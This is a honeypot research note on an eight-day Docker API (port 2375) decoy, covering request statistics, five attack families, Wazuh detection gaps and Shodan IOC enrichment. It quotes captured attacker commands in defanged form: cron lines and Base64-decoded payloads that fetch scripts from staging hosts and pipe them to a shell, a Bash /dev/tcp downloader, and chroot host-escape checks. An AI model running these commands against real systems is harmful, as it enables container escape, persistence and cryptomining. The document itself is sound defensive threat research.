---
type: note
title: 'Eight days on Docker API port 2375: 548 requests, five active attack families, and anti-honeypot canaries'
date: '2026-12-15'
updated: '2026-12-16'
summary: Eight days of exposing a non-executing Docker Remote API decoy on TCP 2375 captured 548 requests from 79 IPs—including 157 high-severity alerts across five attack families (host-mount chroot cron persistence, RedTail container exec, a multi-arch botnet loop, decoupled scanner-to-exploiter staging, and anti-honeypot archive/exec canaries).
techniques: [T1610, T1611, T1609, T1053.003, T1592]
tool: wazuh
---

## Summary

After [six days on unauthenticated Redis](https://uig.me/writing/unauthenticated-redis-six-days/) produced zero exploits and [75 hours on HTTP port 80](https://uig.me/writing/port-80-decoy-three-days/) drew five web RCE families, I repurposed the same Google Cloud VM (`web01`) into a non-executing **Docker Remote API (TCP 2375)** decoy to observe cloud-native container abuse in the wild.

From **2026-12-07 01:22 UTC** to **2026-12-15 10:10 UTC** (8.4 days / ~201 hours, excluding deployment self-tests up to `01:22:50 UTC`), the decoy logged **548 requests from 79 unique source IPs** with zero upload budget gaps and zero host-isolation violations. Unlike Redis, active exploitation arrived within hours—and unlike port 80's spray-and-pray IoT exploits, several Docker actors ran **stateful anti-honeypot checks** before releasing second-stage payloads:

- **First probe** arrived after 2 hours 40 minutes (`04:02 UTC`, `GET /version`); **first container creation** after 9 hours 50 minutes (`11:12 UTC`); **first privileged host-escape attempt** after 18 hours 20 minutes (`19:42 UTC`).
- **157 high-severity alerts (levels 10–13) from 11 unique IPs**, spanning **51 host-escape container creations (`100244`)**, **6 unprivileged creations (`100243`)**, **62 start/`exec` executions (`100245`)**, and **38 image pulls (`100242`)**.
- **Five distinct operator patterns**: `zgrab`-to-`Docker-Client` `chroot /mnt` cron persistence (`zzh`/`cronb.sh`, including a pure-Bash `/dev/tcp` downloader), a 39-cycle Go botnet delivery loop, RedTail cryptominer `exec` directly against decoy running containers, a decoupled `HUNT-A4` scanner-to-exploiter chain, and two anti-honeypot canaries (`PUT/GET /archive` on `/host/root` and dual-path `exec`/container-log nonce verification).
- **One concrete detection gap**: `PUT /containers/<id>/archive` (Docker file upload via `docker cp`, including straight to `/host/root`) currently lands in baseline rule `100240` (level 3) rather than a dedicated high-severity rule.

## Setup and visibility

`web01` ran a small Python HTTP decoy (`hp2-dockertrap.py`) under an unprivileged `hp2mon` account with **zero Linux capabilities**, strict systemd sandboxing, and no Docker daemon installed. It never pulls images, never executes attacker commands, and never initiates outbound traffic; both host (`nftables`) and cloud firewall rules continued to drop all egress except WireGuard to the Wazuh gateway (`hp2-gateway`). Across all 8.4 days, `100200` (Gateway probe), `100202` (internal lateral scan), and non-443 egress remained at **0**.

To elicit realistic post-recon behavior without executing code, the decoy responded to core Docker Engine 26.1.4 (API 1.45) endpoints:

- `/_ping`, `/version`, and `/info` (identifying as `app-prod-01`, Debian 12, 2 vCPU, 4 GiB RAM).
- `/containers/json` returning two plausible running containers (`/nginx-proxy` and `/redis-cache`) and `/images/json` listing `ubuntu:22.04`, `alpine:latest`, and `nginx:1.25-alpine`.
- `/images/create` (pull acknowledgment), `/containers/create` (returning a synthetic 64-hex container ID), `/containers/<id>/start`, `/containers/<id>/exec`, and `/exec/<id>/start`.
- All other endpoints returned `404 {"message":"page not found"}`, while logging every request (method, normalized path, query string, User-Agent, extracted Docker fields, and up to 2 KB of body) as JSON to `/var/log/hp2-docker/requests.jsonl`.

Wazuh decoded the JSON natively with custom rules `100240`–`100245` (levels 3–13). Because the Sentinel workspace migrated mid-experiment on `2026-12-10` (H2-43), all counts below were verified directly against the complete Gateway Wazuh archive (`0` daily upload budget drops).

## Traffic breakdown

| Rule | Level | Category | Alerts | Unique IPs |
|---|---:|---|---:|---:|
| `100244` | 13 | Host-escape container creation (`privileged`, host bind, or `host` ns) | 51 | 8 |
| `100243` | 12 | Standard container creation (no host escape flags) | 6 | 2 |
| `100245` | 12 | Container execution (`container_start`, `container_exec`, `exec_start`) | 62 | 10 |
| `100242` | 10 | Image pull (`POST /images/create`) | 38 | 1 |
| `100241` | 7 | API enumeration (`version`, `info`, `containers_list`, `images_list`) | 135 | 50 |
| `100240` | 3 | Baseline / other requests (`/_ping`, `/archive`, `/json`, web noise) | 256 | 48 |
| **Total** | — | **All TCP 2375 traffic** | **548** | **79** |

Of the 79 unique IPs, **53 spoke Docker API endpoints** while **26 sent only generic HTTP probes** (`GET /`, `/favicon.ico`, `/phpinfo.php`, `/sellers.json`, etc.). By method, `GET` accounted for 296 requests (54.0%), `POST` 178 (32.5%), `HEAD` 63 (11.5%), `DELETE` 6, `PUT` 4, and `OPTIONS` 1.

Activity clustered around two spikes: `2026-12-08` (172 requests / 106 high-severity, driven by one looping botnet operator) and `2026-12-13` (122 requests / 12 high-severity, when three separate escape actors arrived within nine hours).

## Five attack families captured

### 1. `zgrab` → `Docker-Client` host-mount cron persistence (`zzh` / `cronb.sh`, 4 IPs)

Four distinct source IPs followed an identical two-step signature: first probing `GET /v1.16/version` with `Mozilla/5.0 zgrab/0.x`, then returning from the same IP 11 seconds to 35 minutes later with a standard Linux `Docker-Client` CLI to create an `alpine` container mounting `/:/mnt` (without setting `Privileged: true`) and running `chroot /mnt/ /bin/sh -c ...` to overwrite `/etc/crontab` and `/etc/cron.d/zzh`:

- **`101[.]206[.]108[.]14`** (`2026-12-10`, `Docker-Client/1.13.1`): installs `curl` if absent, then writes plaintext `* * * * * root curl hxxp[:]//107[.]189[.]3[.]150/b2f628/cronb.sh|bash` to both `/etc/crontab` and `/etc/cron.d/zzh`.
- **`220[.]248[.]173[.]137`** (`2026-12-10`, `Docker-Client/26.1.4`) and **`221[.]130[.]29[.]85`** (`2026-12-13`, `Docker-Client/19.03.5`): deliver an identical Base64-obfuscated triple-persistence payload decoding to:
  ```sh
  curl -fsSL hxxp[:]//140[.]99[.]32[.]48/b2f628/cronb.sh
  curl -fsSL hxxp[:]//s[.]\n\a-c\s[.]c\om/b2f628/cronb.sh
  * * * * * root python -c "import urllib2; print urllib2.urlopen('hxxp[:]//s[.]\\n\\a-c\\s[.]c\\o\m/t.sh').read()" >.1;chmod +x .1;./.1
  ```
  Notice the shell-escaped backslashes inside the domain (`s[.]na-cs[.]com`)—harmless to `bash`, but designed to break naive string-matching IOC signatures.
- **`111[.]53[.]59[.]190`** (`2026-12-09`, `Docker-Client/20.10.0`): removes the `curl`/`wget` dependency altogether by Base64-decoding a self-contained Bash `/dev/tcp` HTTP client directly onto the host at `/usr/bin/vurl`:
  ```sh
  vurl() {
      IFS=/ read -r proto x host query <<<"$1"
      exec 3<>"/dev/tcp/${host}/${PORT:-80}"
      echo -en "GET /${query} HTTP/1.0\r\nHost: ${host}\r\n\r\n" >&3
      (while read -r l; do echo >&2 "$l"; [[ $l == $'\r' ]] && break; done && cat ) <&3
      exec 3>&-
  }
  vurl $@
  ```
  It then schedules `vurl hxxp[:]//b[.]9-9-8[.]com/brysj/cronb.sh` plus a Python `urllib2` fallback (`b[.]9\-9\-\8[.]com/t.sh`).

### 2. Multi-architecture botnet delivery loop (`194[.]110[.]169[.]141`, 116 high alerts)

Between `2026-12-08 20:36 UTC` and `2026-12-09 02:30 UTC`, a single `Go-http-client/1.1` operator executed **39 full deployment cycles** (`GET /version` → `POST /images/create?fromImage=alpine&tag=latest` → `POST /containers/create` with `/:/mnt` and `NetworkMode=host` → `POST /start`), accounting for 155 of the experiment's 548 total requests.

Because the decoy never executed the payload and outbound traffic was blocked, the operator's callback beacon (`/h?h=$(hostname)&s=docker`) never arrived, prompting it to cycle through **9 command variants** across two staging hosts (`194[.]110[.]169[.]141` and `102[.]220[.]163[.]30`): chaining `wget`, `curl`, `tftp`, and `ftpget` for `fast.sh` and `76d32be0.sh`, and finishing with an inline `uname -m` / `getconf LONG_BIT` architecture switcher downloading `hxxp[:]//102[.]220[.]163[.]30/b/<arch>` (`x86_64`, `aarch64`, `arm7`, `mips`, `mpsl`, `ppc`) to execute as `./mb docker`.

### 3. Container-native execution without creating a container — RedTail (`147[.]15[.]15[.]226`)

On `2026-12-09 22:38 UTC`, `147[.]15[.]15[.]226` connected with the User-Agent **`libredtail-http`** (associated with the RedTail cryptomining campaign). Rather than pulling an image or creating a new container, it called `GET /containers/json`, discovered both decoy running containers (`/nginx-proxy` and `/redis-cache`), and immediately invoked `POST /containers/<id>/exec` + `POST /exec/<id>/start` (detached) on both:

```sh
sh -c "(wget --no-check-certificate -qO- hxxps[:]//217[.]60[.]102[.]5/sh || curl -sk hxxps[:]//217[.]60[.]102[.]5/sh) | sh -s docker"
```

Had `_FAKE_CONTAINERS` been empty, this operator would likely have left after enumeration without ever transmitting its staging URL.

### 4. Decoupled staging and anti-honeypot canaries (3 IPs + 1 upstream scanner)

Three operators went beyond fire-and-forget commands and revealed modern staging and verification tradecraft:

- **Decoupled scanner-to-exploiter (`HUNT-A4` → `a4-20071`)**: `15[.]229[.]167[.]50` (UA `Mozilla/5.0 (HUNT-A4)`) enumerated `/version` and `/containers/json` on `2026-12-07` at `15:18` and `18:37 UTC`. Sixty-five minutes later (`19:42 UTC`), a separate IP (`54[.]86[.]87[.]30`, `python-requests/2.25.1`) arrived, skipped `/version`, checked `/images/json` (seeing `alpine:latest` already present), and launched container `a4-20071` (`Privileged: true`, `/:/host`, `NetworkMode=host`) four times through `2026-12-08`:
  ```sh
  sh -c "(curl -fsS 'hxxp[:]//54[.]86[.]87[.]30:8899/d?p=20071' 2>/dev/null || wget -qO- 'hxxp[:]//54[.]86[.]87[.]30:8899/d?p=20071' 2>/dev/null) | sh ; sleep 1 ; echo A4OK"
  ```
- **Archive write-read canary (`173[.]249[.]44[.]222`, `docker-client/24`)**: On `2026-12-13` (`12:49` and `13:02 UTC`), this actor created privileged `alpine:latest` containers (`ao97628`, `b46371`) with `/:/host`, `NetworkMode=host`, `PidMode=host`, and `Entrypoint: ["sleep", "infinity"]`. Instead of running `exec`, it tested filesystem persistence via Docker's archive API:
  1. `PUT /containers/<id>/archive?path=/tmp` (tar directory `.ao97628/`) → `GET /containers/<id>/archive?path=/tmp/.ao97628/m`
  2. `PUT /containers/<id>/archive?path=/host/root` (tar directory `.hao97628/`) → `GET /containers/<id>/archive?path=/host/root/.hao97628/m`
  When `hp2-dockertrap.py` answered `404`, it immediately stopped and force-deleted the container without releasing a payload—confirming an active write-read canary checking whether `/host/root` is genuinely backed by a real host filesystem.
- **Dual-path execution verification (`45[.]135[.]193[.]222`, `Go-http-client/1.1`)**: On `2026-12-13 16:45 UTC`, this actor created a privileged `/:/host` container named after the target socket (`sys-<victim-ip>-2375-46c46ca4`, `sleep 600`) and executed a nonce verification command via `exec`:
  ```sh
  /bin/sh -c 'echo sysd95b7f04d; chroot /host /bin/sh -c "id; hostname; uname -a" 2>/dev/null || sh -c "id; hostname; uname -a"'
  ```
  It polled `GET /exec/<id>/json` 30 times waiting for completion; when that returned `404`, it automatically fell back to creating a second privileged container (`sysv-8bdbe202`) with the same nonce directly in `Cmd`, polled `GET /containers/sysv-8bdbe202/json` 26 times, requested `/logs?stdout=1&stderr=1`, and force-deleted both containers before aborting.

### 5. Unprivileged container staging + `docker cp` preflight (`60[.]191[.]137[.]103` & `14[.]116[.]219[.]149`)

Across `2026-12-07` through `2026-12-15`, `60[.]191[.]137[.]103` (5 runs, `Docker-Client/20.10.12` and `20.10.21`) and `14[.]116[.]219[.]149` (1 run) repeated an identical 18-request automation loop: creating an **unprivileged** `ubuntu:18.04` container with `Cmd: ["/bin/bash"]`, `Tty: true`, `RestartPolicy: always`, and **no host mounts** (names `risible_grommet`, `zealous_obelus`, `adroit_hirquiticke`), starting it, inspecting it, issuing `HEAD /v1.41/containers/<id>/archive?path=%2Fusr%2Fbin%2F` twice, and calling `POST /restart`.

`HEAD /archive?path=/usr/bin/` is the standard Docker CLI `docker cp` preflight stat call used before uploading a binary into `/usr/bin/`. Because the decoy returned `404`, the CLI aborted before sending the `PUT /archive` binary—and because no escape flags were set, only rule `100243` (and `100245`) caught the attempt.

## Cross-protocol spillover and reconnaissance

Even on Docker port 2375, **`45[.]156[.]129[.]90`** (`python-httpx/0.28.1`) sent a full JSON-RPC 2.0 Model Context Protocol `initialize` probe (`clientInfo: internet-census-mcp-scanner`, `protocolVersion: 2025-06-18`) to `POST /mcp` and `GET /sse` on `2026-12-14`, mirroring the MCP probes seen on port 80 during Experiment 4. Separately, **`159[.]89[.]48[.]228`** enumerated `/info`, `/images/json`, `/containers/json`, and inspected both decoy containers (`/containers/<id>/json`) on three consecutive days (`2026-12-13`–`15`) without attempting creation.

## Detection engineering and decoy findings

1. **Detection gap: `PUT /containers/<id>/archive` is currently level 3 (`100240`).** `173[.]249[.]44[.]222` demonstrated that an attacker can attempt direct writes to `/host/root` via the Docker archive API without ever calling `/exec`. Against a pre-existing container that already mounts host paths (or to stage binaries inside an unprivileged container via `docker cp`), `PUT /containers/*/archive` deserves its own high-severity rule (`100246`, level 12, `T1105` / `T1611`)—especially when `path` references `/host`, `/mnt`, `/etc`, `/root`, or `/usr/bin`.
2. **Don't rely exclusively on host-escape flags.** Only 8 of the 11 active IPs triggered `100244` (host escape). RedTail (`147[.]15[.]15[.]226`) used `exec` on existing containers (`100245`), and two actors staged unprivileged `ubuntu:18.04` containers (`100243`) for `docker cp` injection. Keeping `100243` and `100245` at level 12 caught all three.
3. **Decoy fidelity vs. safety trade-off.** Advertising pre-loaded images (`alpine:latest`) and two running containers captured RedTail's payload and eliminated pull errors for `54[.]86[.]87[.]30` and `45[.]135[.]193[.]222`, while unimplemented state endpoints (`/archive`, `/exec/<id>/json`, `/logs`) exposed how modern Docker exploitation frameworks verify real daemons before dropping second-stage malware.

## External context and IOC enrichment (Shodan, 2026-12-16)

> **Post-publication addendum (queried 2026-12-16T19:40Z via Shodan).** All counts and host profiles below were pulled passively using `GET /shodan/host/count` and `GET /shodan/host/{ip}?history=true` (no active scans were submitted). Because Shodan's `dev`-tier history spans roughly 90 days (mid-September to mid-December 2026) and cloud IPs can rotate quickly, banners captured outside the `2026-12-07`–`2026-12-15` window are flagged explicitly below, and unrelated third-party customer hostnames on potentially compromised or reassigned hosts are omitted.

### Macro exposure and index-visibility check

- **Shodan `port:2375 product:"Docker"` snapshot:** **348** indexed hosts globally on `2026-12-16`, led by the US (81, 23.3%), Germany (39, 11.2%), and Singapore (20, 5.7%). By organization, **DigitalOcean** (45, 12.9%), **Google LLC** (36, 10.3%), and **Microsoft** (31, 8.9%) led the top 15 (with **Linode** at 27 across two org strings and **Amazon** at 20 across three). Version distribution was heavily skewed toward `24.0.7` (226, 64.9%) and `18.06.1-ce` (42, 12.1%)—a concentration that may reflect standardized images or common honeypot templates—while `26.1.4` (the version advertised by `hp2-dockertrap.py`) accounted for **10 hosts (2.9%)**. *(Caveat: this count reflects Shodan's `product:"Docker"` fingerprint only, not every open TCP 2375 port on the internet.)*
- **The victim IP was never indexed in Shodan:** A passive `history=true` lookup on the ephemeral IP used by `web01` across both Experiment 4 and Experiment 5 (11.5 days total, `2026-12-03`–`2026-12-15`; IP withheld) returned **`404` (no retained record)**. While a `404` cannot rule out an incomplete probe, it indicates that the five Docker attack families that hit within hours did **not** discover `web01` through Shodan's public index—consistent with their direct scanning behavior (`zgrab`, `HUNT-A4`) or separate feeds.

### Consolidated IOC and infrastructure table (18 IPs)

Of the 18 notable source, staging, and reconnaissance IPs listed above, **11** returned Shodan host records (`200`) and **7** were not indexed (`404`, meaning no exposed listening service was retained):

| IP (defanged) | Role in Exp 5 | CC / ASN / Provider (Shodan) | Tags (hist) | Shodan status & key services (vs. Dec 7–15 window) |
|---|---|---|---|---|
| `101[.]206[.]108[.]14` | F1 source (`Docker-Client/1.13.1`) | — | — | `404` (not indexed) |
| `220[.]248[.]173[.]137` | F1 source (`Docker-Client/26.1.4`) | CN / `AS4837` China Unicom Hunan | `database`, `eol-product`, `scanner` | **In window (23 hits):** 19 open ports including `MySQL/5.7.38-log` (3306), `nginx` LNMP stack, `Pure-FTPd` (8885) |
| `221[.]130[.]29[.]85` | F1 source (`Docker-Client/19.03.5`) | CN / `AS56046` China Mobile Jiangsu | `eol-product`, `pqc`, `scanner`, `self-signed` | **Last seen Dec 16** (0 in window): `OpenSSH/10.0` (22, Dec 16); older captures show `RabbitMQ/3.8.2` (5672, Nov 3) |
| `111[.]53[.]59[.]190` | F1 source (`Docker-Client/20.10.0`) | — | — | `404` (not indexed) |
| `107[.]189[.]3[.]150` | F1 staging (`cronb.sh`) | LU / `AS53667` FranTech Solutions | `pqc` | **In window (1 hit):** `OpenSSH/8.9p1` Ubuntu (22, Dec 15); `Netdata/2.10.0-nightly` (19999, last seen Dec 4) |
| `140[.]99[.]32[.]48` | F1 staging (`cronb.sh`) | — | — | `404` (not indexed) |
| `194[.]110[.]169[.]141` | F2 source + staging (Go loop) | TR / `AS219450` Voyar Verimerkezi | `self-signed` | **Stale (Nov 27, 0 in window):** `8181/tcp` self-signed TLS (stale rDNS omitted) |
| `102[.]220[.]163[.]30` | F2 staging (`/b/<arch>`) | NG / `AS197769` VPS Dedicated LLC | `database`, `eol-product` | **In window (21 hits):** shifted from Ubuntu (`OpenSSH/9.6p1`, `nginx/1.24.0`, Dec 7) to CentOS-style banners (`OpenSSH/7.4`, `Apache/2.4.6`, `MariaDB/5.5.68`) plus **anonymous `vsFTPd 3.0.2` (21/tcp, `230 Login successful`)** on Dec 8 17:38Z |
| `147[.]15[.]15[.]226` | F3 source (RedTail) | US / `AS31898` Oracle Corporation | `cloud`, `pqc` | **In window (6 hits):** `OpenSSH/8.7` (22), `Apache/2.4.25` serving **DVWA v1.10 setup page** (8080, Dec 9 11:36Z), and **Pritunl** (443, Dec 10–11) |
| `217[.]60[.]102[.]5` | F3 staging (RedTail HTTPS `/sh`) | TR / `AS209373` SWISSNET LLC | `pqc` | **Stale (Oct 26, 0 in window):** `443/tcp` default `nginx` |
| `15[.]229[.]167[.]50` | F4 scanner (`HUNT-A4`) | BR / `AS16509` Amazon Data Services Brazil | `cloud` | **Stale (Oct 21, 0 in window):** `AWS ELB 2.0` / `Apache/2.4.62` (likely prior AWS tenant; see note below) |
| `54[.]86[.]87[.]30` | F4 exploiter + staging (`a4-20071`, `:8899`) | US / `AS14618` Amazon Technologies Inc. | `cloud`, `pqc`, `scanner` | **In window (1 hit):** bare `HTTP/1.0 200 OK` (`Content-Length: 3`) on `80/tcp` (Dec 15); older Oct–Nov banners were `AWS ELB 2.0`. Port `8899` not indexed |
| `173[.]249[.]44[.]222` | F4 canary (archive write-read) | DE / `AS51167` Contabo GmbH | `open-dir`, `self-signed` | **In window (4 hits):** `443/tcp` `SimpleHTTP/0.6 Python/3.12.3` open directory listing with self-signed cert (`CN=173[.]249[.]44[.]222`, issued `2026-11-24`, Dec 9/10/15); `18080/tcp` RouterOS page (Dec 15) |
| `45[.]135[.]193[.]222` | F4 canary (dual-path nonce) | — | — | `404` (not indexed) |
| `60[.]191[.]137[.]103` | F5 source (`docker cp`, 5 runs) | — | — | `404` (not indexed) |
| `14[.]116[.]219[.]149` | F5 source (`docker cp`, 1 run) | — | — | `404` (not indexed) |
| `45[.]156[.]129[.]90` | Recon (MCP probe) | US / `AS211680` INAP-CHI-1 | `scanner` | **In window (1 hit):** `8028/tcp` (Dec 12); rDNS `sh-chi-us-gp1-wk136a[.]internet-census[.]org` |
| `159[.]89[.]48[.]228` | Recon (3-day inspector) | — | — | `404` (not indexed) |

### Key infrastructure takeaways

1. **RedTail (`147[.]15[.]15[.]226`) launched from an exposed DVWA + Pritunl cloud VM.** Eleven hours before hitting `web01` (`2026-12-09 22:38 UTC`), Shodan captured port `8080` on this Oracle Cloud host serving the *Damn Vulnerable Web Application* setup page alongside a Pritunl VPN interface on port `443`—strongly consistent with a compromised lab/VPN node being used as a scanning and execution relay, separate from its Turkish VPS staging host (`217[.]60[.]102[.]5`, `AS209373`).
2. **Family 2's staging host (`102[.]220[.]163[.]30`) exposed anonymous FTP hours before the `ftpget` campaign.** Its banner profile flipped from Ubuntu (`OpenSSH/9.6p1`, `nginx/1.24.0`) on `2026-12-07` (with a single `2222/tcp` `SSH-2.0-Go` capture at `17:29 UTC`) to CentOS-style services (`OpenSSH/7.4`, `Apache/2.4.6`) on `2026-12-08`, and Shodan recorded `vsFTPd 3.0.2` returning `230 Login successful` on `21/tcp` at `17:38 UTC`—roughly three hours before the 39-cycle loop began testing `ftpget` alongside HTTP and TFTP.
3. **Family 1 separated ISP relays from VPS staging.** The two indexed `zgrab` → `Docker-Client` senders (`220[.]248[.]173[.]137` and `221[.]130[.]29[.]85`) sit on Chinese telecom ASNs running unrelated, older application stacks (and tagged `scanner`), matching compromised hosts executing whichever `Docker-Client` version was installed locally (`26.1.4` vs. `19.03.5`), while their `cronb.sh` staging host (`107[.]189[.]3[.]150`) sat on a European VPS (`AS53667`, Luxembourg).
4. **Sharp OPSEC contrast between the two canary operators.** `173[.]249[.]44[.]222` (Contabo VPS) kept a Python `SimpleHTTP/0.6` directory listing open over self-signed TLS on `443/tcp` both before and after its `2026-12-13` probe (plus a RouterOS web page on `18080/tcp` on Dec 15, possibly proxied), whereas `45[.]135[.]193[.]222` exposed nothing in Shodan (`404`).
5. **Cloud IP reuse requires strict timestamp discipline.** Both `15[.]229[.]167[.]50` (`HUNT-A4`) and `54[.]86[.]87[.]30` (`a4-20071`) are on AWS, and both carried older `AWS ELB 2.0` banners from October–November 2026 tied to unrelated domains—a reminder not to attribute stale Elastic IP/ELB banners to an attacker without an in-window capture. By contrast, `54[.]86[.]87[.]30`'s lone in-window hit (Dec 15) was a minimal `HTTP/1.0 200 OK` (`Content-Length: 3`) with a `scanner` tag, and `45[.]156[.]129[.]90`'s reverse DNS confirmed its declared `internet-census-mcp-scanner` affiliation.

## Comparison across Honeypot #2 decoy experiments

| Experiment | Exposed port | Duration | Requests | Unique IPs | High-severity alerts | Dominant behavior |
|---|---|---:|---:|---:|---:|---|
| Exp 3 ([Note](https://uig.me/writing/unauthenticated-redis-six-days/)) | Redis `6379` | 6.0 days | 976 | 117 | 0 | 74% cross-protocol noise, recon only |
| Exp 4 ([Note](https://uig.me/writing/port-80-decoy-three-days/)) | HTTP `80` | 3.1 days | 871 | 216 | 9 (L10–L12) | Legacy IoT/PHP RCE spray (Mozi, TP-Link, PHPUnit) |
| **Exp 5 (this note)** | **Docker `2375`** | **8.4 days** | **548** | **79** | **157 (L10–L13)** | **Container escape, cron persistence, RedTail, anti-honeypot canaries** |

## Takeaways

1. **Docker 2375 has the highest signal-to-noise ratio of the three decoys.** Despite generating the fewest total requests (548 across 8.4 days), 28.6% of all traffic was active exploitation (`level >= 10`), versus 1.0% on HTTP 80 and 0% on Redis 6379.
2. **Host-mount `chroot` without `Privileged: true` remains the workhorse escape.** Five of the eight escape IPs mounted `/:/mnt` and ran `chroot /mnt/` without requesting `--privileged`, confirming that detection rules must flag sensitive bind mounts independently of `Privileged: true`.
3. **Watch the archive API, not just `create` and `exec`.** Both `docker cp` staging (`HEAD /archive`) and anti-honeypot host-write verification (`PUT/GET /archive?path=/host/root`) appeared in just eight days of traffic—making `/containers/*/archive` a blind spot if ignored in Docker daemon monitoring.
4. **Modern cloud-native campaigns verify execution before dropping stage-2 payloads.** Both `173[.]249[.]44[.]222` (write-read archive canary) and `45[.]135[.]193[.]222` (nonce + dual-container fallback + self-cleanup) aborted cleanly once the decoy failed state checks—showing how far automated Docker tooling has matured beyond simple fire-and-forget scripts.
